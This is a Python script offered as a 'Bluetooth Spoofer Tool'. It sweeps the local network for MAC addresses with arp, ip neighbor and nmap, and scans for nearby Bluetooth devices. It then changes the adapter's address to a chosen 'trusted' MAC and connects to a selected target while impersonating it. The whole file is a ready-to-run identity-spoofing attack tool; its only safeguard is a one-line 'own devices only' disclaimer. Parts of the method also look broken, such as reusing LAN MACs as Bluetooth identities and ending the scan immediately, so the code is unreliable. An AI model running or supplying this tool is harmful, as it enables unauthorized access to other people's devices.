#!/usr/bin/env python3
"""
Bluetooth Spoofer Tool - LAN MAC Discovery + Bluetooth Spoofing
Use with caution and only on your own devices!
"""

import subprocess
import re
import sys
import time
import argparse
from threading import Thread
import socket
import netifaces

class BTSpoofer:
    def __init__(self, interface="hci0"):
        self.interface = interface
        self.lan_macs = []
        self.bluetooth_devices = []
        
    def run_command(self, cmd, shell=False):
        """Execute system command and return output"""
        try:
            if shell:
                result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
            else:
                result = subprocess.run(cmd.split(), capture_output=True, text=True)
            return result.stdout, result.stderr, result.returncode
        except Exception as e:
            return "", str(e), 1

    def get_network_interfaces(self):
        """Get all network interfaces"""
        return netifaces.interfaces()

    def discover_lan_macs(self):
        """Discover all MAC addresses in LAN using multiple methods"""
        print("[+] Discovering MAC addresses in LAN...")
        self.lan_macs = []
        
        # Method 1: ARP table scan
        stdout, stderr, code = self.run_command("arp -a")
        if code == 0:
            macs = re.findall(r'([0-9A-Fa-f]{2}[:-][0-9A-Fa-f]{2}[:-][0-9A-Fa-f]{2}[:-][0-9A-Fa-f]{2}[:-][0-9A-Fa-f]{2}[:-][0-9A-Fa-f]{2})', stdout)
            self.lan_macs.extend(macs)
        
        # Method 2: IP neighbor
        stdout, stderr, code = self.run_command("ip neighbor show")
        macs = re.findall(r'([0-9A-Fa-f]{2}[:-][0-9A-Fa-f]{2}[:-][0-9A-Fa-f]{2}[:-][0-9A-Fa-f]{2}[:-][0-9A-Fa-f]{2}[:-][0-9A-Fa-f]{2})', stdout)
        self.lan_macs.extend(macs)
        
        # Method 3: nmap scan (if available)
        stdout, stderr, code = self.run_command("nmap -sn 192.168.1.0/24", shell=True)
        if code == 0:
            macs = re.findall(r'([0-9A-Fa-f]{2}[:-][0-9A-Fa-f]{2}[:-][0-9A-Fa-f]{2}[:-][0-9A-Fa-f]{2}[:-][0-9A-Fa-f]{2}[:-][0-9A-Fa-f]{2})', stdout)
            self.lan_macs.extend(macs)
        
        # Remove duplicates
        self.lan_macs = list(set(self.lan_macs))
        print(f"[+] Found {len(self.lan_macs)} unique MAC addresses in LAN")
        return self.lan_macs

    def scan_bluetooth_devices(self, timeout=10):
        """Scan for Bluetooth devices"""
        print(f"[+] Scanning for Bluetooth devices for {timeout} seconds...")
        self.bluetooth_devices = []
        
        # Start bluetoothctl scan
        proc = subprocess.Popen(['bluetoothctl'], stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=True)
        
        # Send scan commands
        commands = ["power on", "scan on", f"exit\n"]
        for cmd in commands:
            proc.stdin.write(cmd + "\n")
            proc.stdin.flush()
            time.sleep(0.5)
        
        # Capture output for specified time
        time.sleep(timeout)
        
        # Get devices using bluetoothctl
        stdout, stderr, code = self.run_command("bluetoothctl devices")
        if code == 0:
            lines = stdout.split('\n')
            for line in lines:
                if 'Device' in line:
                    parts = line.split()
                    if len(parts) >= 2:
                        mac = parts[1]
                        name = ' '.join(parts[2:]) if len(parts) > 2 else 'Unknown'
                        self.bluetooth_devices.append((mac, name))
        
        print(f"[+] Found {len(self.bluetooth_devices)} Bluetooth devices")
        return self.bluetooth_devices

    def install_dependencies(self):
        """Check and install required dependencies"""
        dependencies = {
            'macchanger': 'apt-get install macchanger',
            'bluetooth': 'apt-get install bluez bluez-tools',
            'netifaces': 'pip3 install netifaces'
        }
        
        print("[+] Checking dependencies...")
        for dep, install_cmd in dependencies.items():
            if dep in ['macchanger', 'bluetoothctl']:
                stdout, stderr, code = self.run_command(f"which {dep}")
                if code != 0:
                    print(f"[-] {dep} not found. Install with: {install_cmd}")
                    return False
            else:
                try:
                    if dep == 'netifaces':
                        import netifaces
                except ImportError:
                    print(f"[-] {dep} not found. Install with: {install_cmd}")
                    return False
        print("[+] All dependencies satisfied")
        return True

    def spoof_bluetooth_mac(self, new_mac):
        """Spoof Bluetooth MAC address using macchanger"""
        print(f"[+] Spoofing Bluetooth MAC to: {new_mac}")
        
        # Stop Bluetooth service
        self.run_command("sudo systemctl stop bluetooth")
        time.sleep(1)
        
        # Bring interface down
        self.run_command(f"sudo hciconfig {self.interface} down")
        time.sleep(1)
        
        # Use macchanger to change MAC
        stdout, stderr, code = self.run_command(f"sudo macchanger -m {new_mac} {self.interface}")
        if code == 0:
            print(f"[+] MAC address changed successfully")
            print(stdout)
        else:
            print(f"[-] MAC change failed: {stderr}")
            return False
        
        # Bring interface up
        self.run_command(f"sudo hciconfig {self.interface} up")
        time.sleep(1)
        
        # Restart Bluetooth service
        self.run_command("sudo systemctl start bluetooth")
        time.sleep(2)
        
        # Verify new MAC
        stdout, stderr, code = self.run_command(f"hciconfig {self.interface}")
        if new_mac.replace(':', '').lower() in stdout.lower():
            print(f"[+] MAC spoofing verified: {new_mac}")
            return True
        else:
            print("[-] MAC spoofing verification failed")
            return False

    def connect_to_bluetooth(self, target_mac, trusted_mac):
        """Attempt to connect to Bluetooth device using spoofed MAC"""
        print(f"[+] Attempting connection to {target_mac} as {trusted_mac}")
        
        # Spoof MAC first
        if not self.spoof_bluetooth_mac(trusted_mac):
            return False
        
        # Wait for Bluetooth service to stabilize
        time.sleep(3)
        
        # Attempt connection
        commands = [
            "power on",
            "agent on", 
            "default-agent",
            f"connect {target_mac}",
            "quit"
        ]
        
        for cmd in commands:
            stdout, stderr, code = self.run_command(f"bluetoothctl -- {cmd}")
            print(f"[bluetoothctl] {cmd}: {stdout}")
            if "Connected: yes" in stdout:
                print(f"[+] Successfully connected to {target_mac}!")
                return True
            time.sleep(2)
        
        print(f"[-] Failed to connect to {target_mac}")
        return False

    def interactive_mode(self):
        """Interactive mode for user selection"""
        print("\n" + "="*50)
        print("Bluetooth Spoofer Tool - Interactive Mode")
        print("="*50)
        
        if not self.install_dependencies():
            print("[-] Please install missing dependencies first")
            return
        
        # Discover LAN MACs
        lan_macs = self.discover_lan_macs()
        if not lan_macs:
            print("[-] No MAC addresses found in LAN")
            return
        
        print("\n[+] LAN MAC Addresses found:")
        for i, mac in enumerate(lan_macs[:10]):  # Show first 10
            print(f"    {i+1}. {mac}")
        if len(lan_macs) > 10:
            print(f"    ... and {len(lan_macs) - 10} more")
        
        # Scan Bluetooth devices
        bt_devices = self.scan_bluetooth_devices()
        if not bt_devices:
            print("[-] No Bluetooth devices found")
            return
        
        print("\n[+] Bluetooth Devices found:")
        for i, (mac, name) in enumerate(bt_devices):
            print(f"    {i+1}. {mac} - {name}")
        
        # User selection
        try:
            bt_choice = int(input("\n[?] Select target Bluetooth device (number): ")) - 1
            if bt_choice < 0 or bt_choice >= len(bt_devices):
                print("[-] Invalid selection")
                return
            
            target_mac = bt_devices[bt_choice][0]
            print(f"[+] Target device: {target_mac}")
            
            # Select MAC to spoof
            mac_choice = int(input("[?] Select MAC address to spoof (number, or 0 for manual entry): "))
            if mac_choice == 0:
                trusted_mac = input("[?] Enter MAC address to spoof: ")
            else:
                trusted_mac = lan_macs[mac_choice - 1]
            
            # Confirm and execute
            print(f"\n[!] Ready to spoof:")
            print(f"    Target Bluetooth: {target_mac}")
            print(f"    Spoofed MAC: {trusted_mac}")
            
            confirm = input("\n[?] Proceed? (y/N): ")
            if confirm.lower() == 'y':
                self.connect_to_bluetooth(target_mac, trusted_mac)
            else:
                print("[-] Operation cancelled")
                
        except (ValueError, IndexError) as e:
            print("[-] Invalid input")
        except KeyboardInterrupt:
            print("\n[-] Operation cancelled by user")

def main():
    parser = argparse.ArgumentParser(description="Bluetooth Spoofer Tool")
    parser.add_argument("-i", "--interface", default="hci0", help="Bluetooth interface")
    parser.add_argument("-t", "--target", help="Target Bluetooth MAC")
    parser.add_argument("-s", "--spoof", help="MAC address to spoof")
    parser.add_argument("--scan-only", action="store_true", help="Only scan for devices")
    
    args = parser.parse_args()
    
    spoofer = BTSpoofer(args.interface)
    
    if args.scan_only:
        spoofer.discover_lan_macs()
        spoofer.scan_bluetooth_devices()
    elif args.target and args.spoof:
        spoofer.connect_to_bluetooth(args.target, args.spoof)
    else:
        spoofer.interactive_mode()

if __name__ == "__main__":
    # Check if running as root
    if subprocess.run("id -u".split(), capture_output=True).stdout.decode().strip() != "0":
        print("[-] This tool requires root privileges. Run with sudo.")
        sys.exit(1)
    
    main()
